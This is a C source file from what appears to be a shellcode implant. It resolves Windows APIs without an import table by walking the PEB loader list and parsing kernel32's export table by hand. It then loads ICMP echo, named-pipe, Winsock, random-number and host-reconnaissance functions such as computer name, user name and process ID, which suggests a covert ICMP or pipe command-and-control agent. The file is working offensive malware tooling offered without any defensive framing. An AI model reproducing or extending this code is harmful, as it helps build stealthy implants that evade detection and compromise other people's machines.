/*
 * PEB-based Windows API resolution for position-independent shellcode.
 *
 * Walks the PEB→LDR→InMemoryOrderModuleList to find kernel32.dll base,
 * then uses kernel32!GetProcAddress to resolve everything else.
 *
 * This code MUST be compiled as position-independent — no global string
 * literals, no import table, no relocations.
 */

#include "win_api.h"

/* String comparison that works without CRT */
static int sc_stricmp(const char *a, const char *b)
{
    while (*a && *b) {
        char ca = *a, cb = *b;
        if (ca >= 'A' && ca <= 'Z') ca += 32;
        if (cb >= 'A' && cb <= 'Z') cb += 32;
        if (ca != cb) return ca - cb;
        a++; b++;
    }
    return (unsigned char)*a - (unsigned char)*b;
}

/* Wide string to narrow comparison (for PEB module names) */
static int sc_wstricmp_narrow(const uint16_t *wide, const char *narrow)
{
    while (*wide && *narrow) {
        char cw = (char)*wide, cn = *narrow;
        if (cw >= 'A' && cw <= 'Z') cw += 32;
        if (cn >= 'A' && cn <= 'Z') cn += 32;
        if (cw != cn) return cw - cn;
        wide++; narrow++;
    }
    return (unsigned char)(char)*wide - (unsigned char)*narrow;
}

/* ── PEB structures (minimal, works for both x86 and x64) ────── */

/*
 * PEB_LDR_OFFSET: offset of Ldr pointer in PEB
 * LDR_MEMORDER_OFFSET: offset of InMemoryOrderModuleList in PEB_LDR_DATA
 *
 * When traversing InMemoryOrderModuleList, `entry` points to the
 * InMemoryOrderLinks field within LDR_DATA_TABLE_ENTRY.  All offsets
 * below are relative to InMemoryOrderLinks, NOT to the start of the entry.
 *
 * x64 LDR_DATA_TABLE_ENTRY layout:
 *   +0x00 InLoadOrderLinks
 *   +0x10 InMemoryOrderLinks  ← entry
 *   +0x30 DllBase             → relative to entry = 0x20
 *   +0x60 BaseDllName.Buffer  → relative to entry = 0x50
 *
 * x86 LDR_DATA_TABLE_ENTRY layout:
 *   +0x00 InLoadOrderLinks
 *   +0x08 InMemoryOrderLinks  ← entry
 *   +0x18 DllBase             → relative to entry = 0x10
 *   +0x30 BaseDllName.Buffer  → relative to entry = 0x28
 */
#ifdef _WIN64
    #define PEB_LDR_OFFSET           0x18
    #define LDR_MEMORDER_OFFSET      0x20
    #define DLLBASE_FROM_MEMORDER    0x20  /* 0x30 - 0x10 */
    #define BASENAME_BUF_FROM_MEMORDER 0x50  /* 0x60 - 0x10 */
#else
    #define PEB_LDR_OFFSET           0x0C
    #define LDR_MEMORDER_OFFSET      0x14
    #define DLLBASE_FROM_MEMORDER    0x10  /* 0x18 - 0x08 */
    #define BASENAME_BUF_FROM_MEMORDER 0x28  /* 0x30 - 0x08 */
#endif

static void *get_peb(void)
{
#ifdef _WIN64
    void *peb;
    __asm__ volatile ("mov %%gs:0x60, %0" : "=r"(peb));
    return peb;
#else
    void *peb;
    __asm__ volatile ("mov %%fs:0x30, %0" : "=r"(peb));
    return peb;
#endif
}

/* Walk PEB to find a DLL by name. Returns its base address. */
static void *find_module(const char *name)
{
    uint8_t *peb = (uint8_t *)get_peb();
    uint8_t *ldr = *(uint8_t **)(peb + PEB_LDR_OFFSET);
    uint8_t *list_head = ldr + LDR_MEMORDER_OFFSET;
    uint8_t *entry = *(uint8_t **)list_head;

    while (entry != list_head) {
        /*
         * entry points to InMemoryOrderLinks within LDR_DATA_TABLE_ENTRY.
         * All offsets are relative to this field.
         */
        void *base = *(void **)(entry + DLLBASE_FROM_MEMORDER);
        uint16_t *dll_name = *(uint16_t **)(entry + BASENAME_BUF_FROM_MEMORDER);

        if (dll_name && sc_wstricmp_narrow(dll_name, name) == 0) {
            return base;
        }
        entry = *(uint8_t **)entry;  /* Flink */
    }
    return 0;
}

/* Manually parse PE export table to find a function (fallback for GetProcAddress itself) */
static void *find_export(void *module_base, const char *func_name)
{
    uint8_t *base = (uint8_t *)module_base;
    uint32_t pe_offset = *(uint32_t *)(base + 0x3C);
    uint8_t *pe = base + pe_offset;

    /* Export directory RVA is at offset 0x88 (x64) or 0x78 (x86) in the PE optional header */
#ifdef _WIN64
    uint32_t export_rva = *(uint32_t *)(pe + 0x88);
#else
    uint32_t export_rva = *(uint32_t *)(pe + 0x78);
#endif
    if (export_rva == 0) return 0;

    uint8_t *export_dir = base + export_rva;
    uint32_t num_names     = *(uint32_t *)(export_dir + 0x18);
    uint32_t *addr_table   = (uint32_t *)(base + *(uint32_t *)(export_dir + 0x1C));
    uint32_t *name_table   = (uint32_t *)(base + *(uint32_t *)(export_dir + 0x20));
    uint16_t *ordinal_table = (uint16_t *)(base + *(uint32_t *)(export_dir + 0x24));

    for (uint32_t i = 0; i < num_names; i++) {
        const char *name = (const char *)(base + name_table[i]);
        if (sc_stricmp(name, func_name) == 0) {
            return base + addr_table[ordinal_table[i]];
        }
    }
    return 0;
}

/* ── Global API table ────────────────────────────────────────── */

win_api_t api;

/*
 * Resolve all APIs. Returns:
 *   0   = all OK
 *  -1   = kernel32 not found in PEB
 *  -2   = GetProcAddress or LoadLibraryA not found in exports
 *  -3   = core kernel32 functions missing (CreateFileA/ReadFile/WriteFile/CloseHandle)
 *  -4   = iphlpapi.dll or ICMP functions missing
 *  -5   = ws2_32.dll or inet_addr missing
 *  -6   = bcrypt.dll or BCryptGenRandom missing
 *
 * Even on failure, all successfully-resolved APIs remain in the `api` struct
 * so callers can still use (e.g.) CreateFileA for debug output.
 */
int sc_resolve_apis(void)
{
    /* Step 1: Find kernel32.dll via PEB */
    void *kernel32 = find_module("kernel32.dll");
    if (!kernel32) return -1;

    /* Step 2: Manually find GetProcAddress and LoadLibraryA from kernel32 exports */
    api.GetProcAddress = (fn_GetProcAddress)find_export(kernel32, "GetProcAddress");
    api.LoadLibraryA   = (fn_LoadLibraryA)find_export(kernel32, "LoadLibraryA");
    if (!api.GetProcAddress || !api.LoadLibraryA) return -2;

    /* Step 3: Resolve remaining kernel32 functions via GetProcAddress */
    api.CreateFileA    = (fn_CreateFileA)   api.GetProcAddress(kernel32, "CreateFileA");
    api.ReadFile       = (fn_ReadFile)      api.GetProcAddress(kernel32, "ReadFile");
    api.WriteFile      = (fn_WriteFile)     api.GetProcAddress(kernel32, "WriteFile");
    api.CloseHandle    = (fn_CloseHandle)   api.GetProcAddress(kernel32, "CloseHandle");
    api.Sleep          = (fn_Sleep)         api.GetProcAddress(kernel32, "Sleep");
    api.VirtualAlloc   = (fn_VirtualAlloc)  api.GetProcAddress(kernel32, "VirtualAlloc");
    api.VirtualFree    = (fn_VirtualFree)   api.GetProcAddress(kernel32, "VirtualFree");
    api.GetLastError   = (fn_GetLastError)  api.GetProcAddress(kernel32, "GetLastError");
    api.ExitThread     = (fn_ExitThread)    api.GetProcAddress(kernel32, "ExitThread");
    api.WaitNamedPipeA = (fn_WaitNamedPipeA)api.GetProcAddress(kernel32, "WaitNamedPipeA");
    api.PeekNamedPipe  = (fn_PeekNamedPipe) api.GetProcAddress(kernel32, "PeekNamedPipe");
    api.GetComputerNameA  = (fn_GetComputerNameA) api.GetProcAddress(kernel32, "GetComputerNameA");
    api.GetCurrentProcessId = (fn_GetCurrentProcessId)api.GetProcAddress(kernel32, "GetCurrentProcessId");
    api.GetModuleFileNameA = (fn_GetModuleFileNameA)api.GetProcAddress(kernel32, "GetModuleFileNameA");
    api.GetTickCount      = (fn_GetTickCount) api.GetProcAddress(kernel32, "GetTickCount");

    if (!api.CreateFileA || !api.ReadFile || !api.WriteFile || !api.CloseHandle)
        return -3;

    /* advapi32.dll for GetUserNameA */
    {
        HMODULE advapi32 = api.LoadLibraryA("advapi32.dll");
        if (advapi32)
            api.GetUserNameA = (fn_GetUserNameA)api.GetProcAddress(advapi32, "GetUserNameA");
    }

    /* Step 4: Load iphlpapi.dll and resolve ICMP functions */
    HMODULE iphlpapi = api.LoadLibraryA("iphlpapi.dll");
    if (iphlpapi) {
        api.IcmpCreateFile  = (fn_IcmpCreateFile)  api.GetProcAddress(iphlpapi, "IcmpCreateFile");
        api.IcmpCloseHandle = (fn_IcmpCloseHandle) api.GetProcAddress(iphlpapi, "IcmpCloseHandle");
        api.IcmpSendEcho    = (fn_IcmpSendEcho)    api.GetProcAddress(iphlpapi, "IcmpSendEcho");
    }
    if (!api.IcmpCreateFile || !api.IcmpSendEcho) return -4;

    /* Step 5: Load ws2_32.dll for inet_addr */
    HMODULE ws2 = api.LoadLibraryA("ws2_32.dll");
    if (ws2) {
        api.WSAStartup = (fn_WSAStartup)api.GetProcAddress(ws2, "WSAStartup");
        api.inet_addr  = (fn_inet_addr) api.GetProcAddress(ws2, "inet_addr");
    }
    if (!api.inet_addr) return -5;

    /* Step 6: Load bcrypt.dll for random bytes */
    HMODULE bcrypt = api.LoadLibraryA("bcrypt.dll");
    if (bcrypt) {
        api.BCryptGenRandom = (fn_BCryptGenRandom)api.GetProcAddress(bcrypt, "BCryptGenRandom");
    }
    if (!api.BCryptGenRandom) return -6;

    return 0;
}
